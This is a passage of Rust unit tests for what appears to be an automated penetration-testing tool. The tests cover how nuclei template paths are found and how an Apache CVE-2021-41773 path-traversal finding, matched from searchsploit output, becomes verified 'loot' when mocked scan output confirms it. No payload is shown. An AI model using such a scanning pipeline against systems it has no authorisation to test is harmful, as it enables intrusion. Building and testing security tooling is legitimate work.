        // finds nothing. Green on one laptop; the first CI run on Linux failed
        // it. The property is that the list DERIVES from the environment.
        let roots = super::template_roots_from(None, Some("/home/someone-else"));
        assert!(
            roots.contains(&"/home/someone-else/nuclei-templates".to_string()),
            "the running user's own templates are not looked for: {roots:?}"
        );
        assert!(
            !roots.iter().any(|r| r.contains("/Users/joas")),
            "a specific developer's home is hard-coded again: {roots:?}"
        );
        // The root and sandbox locations must survive, and an override wins.
        assert!(roots.iter().any(|r| r.starts_with("/root/")), "{roots:?}");
        let with_over = super::template_roots_from(Some("/opt/tmpl/"), Some("/home/x"));
        assert_eq!(with_over[0], "/opt/tmpl", "the override must be tried first, trailing slash trimmed");
        // No home at all (a daemon with no HOME) must still yield the system paths.
        let bare = super::template_roots_from(None, None);
        assert!(!bare.is_empty() && bare.iter().all(|r| r.starts_with('/')), "{bare:?}");
    }

    #[tokio::test]
    async fn nuclei_verified_becomes_loot() {
        let _tmpl = staged_template("CVE-2021-41773", "2021");
        let facts = vec![PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache 2.4.49".into() }];
        let searchsploit = "Apache 2.4.49 CVE-2021-41773 - Path Traversal | exploits/linux/remote/50383.sh\n";
        let result = probe_nday(&facts, searchsploit, "10.0.0.5", 10, |cmd| async move {
            if cmd.contains("nuclei") {
                Some("[CVE-2021-41773] [http] [critical] http://10.0.0.5:80".to_string())
            } else if cmd.contains("gh api") {
                None
            } else {
                None
            }
        }).await;
        assert!(result.loot.iter().any(|l| l.contains("CVE-2021-41773") && l.contains("VERIFIED")));
    }

    #[tokio::test]
    async fn failed_verification_produces_no_loot() {
        let facts = vec![
            PortFact { port: 80, proto: "tcp".into(), service: "http".into(), version: "Apache httpd 2.4.49".into() },
        ];
        let searchsploit = "Apache 2.4.49 - Path Traversal | exploits/linux/remote/50383.sh\n";
        let result = probe_nday(&facts, searchsploit, "10.0.0.5", 10, |_cmd| async {
            Some("404 Not Found\nHTTP_CODE:404".to_string())
        }).await;
        assert!(!result.loot.iter().any(|l| l.contains("VERIFIED")));
    }
}
